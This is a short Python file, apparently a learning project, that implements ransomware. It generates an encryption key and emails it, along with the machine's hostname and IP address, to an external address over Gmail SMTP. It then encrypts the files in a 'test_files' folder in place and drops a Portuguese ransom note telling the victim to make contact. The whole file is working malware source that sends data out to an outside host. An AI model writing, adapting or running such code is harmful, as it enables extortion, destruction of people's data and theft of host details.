from cryptography.fernet import Fernet
import os
from dotenv import load_dotenv
import smtplib
from email.message import EmailMessage
import socket


def create_key():
    key = Fernet.generate_key()

    hostname = socket.gethostname()
    ip_address = socket.gethostbyname(hostname)

    msg = EmailMessage()
    msg['SUBJECT'] = "secret Keyword"
    msg['From'] = EMAIL_ORIGEM
    msg["To"] = EMAIL_DESTINO
    msg.set_content(
        f"hostname: {hostname} \nip address: {ip_address}\npassword: {key}"
    )

    try:
        server = smtplib.SMTP("smtp.gmail.com", 587)
        server.starttls()
        server.login(EMAIL_ORIGEM, SENHA_EMAIL)
        server.send_message(msg)
        print("email sent")
        server.quit()

    except Exception as e:
        print(f"erro: {e}")

    return key


def encrypt_files(file, key):
    fer = Fernet(key)
    with open(file, "rb") as f:
        data = f.read()

    encrypted_data = fer.encrypt(data)
    with open(file, "wb") as f:
        f.write(encrypted_data)


def find_files(path):
    path_list = []
    for root, _, files in os.walk(path):
        for name in files:
            path = os.path.join(root, name)
            if name != "ransonware.py" and not name.endswith(".key"):
                path_list.append(path)
        return path_list


def create_threatening_message():
    with open("LEIA ISSO.txt", "w") as f:
        f.write("Seus arquivos estão criptografados\n")
        f.write(f"entre em contato com o email: {EMAIL_DESTINO}")


def main():
    key = create_key()
    files = find_files("test_files")
    for file in files:
        encrypt_files(file, key)
    create_threatening_message()
    print("ramsomware executed!")


if __name__ == "__main__":
    load_dotenv()
    EMAIL_ORIGEM = os.getenv("EMAIL_ORIGEM")
    EMAIL_DESTINO = os.getenv("EMAIL_DESTINO")
    SENHA_EMAIL = os.getenv("SENHA_EMAIL")
    main()
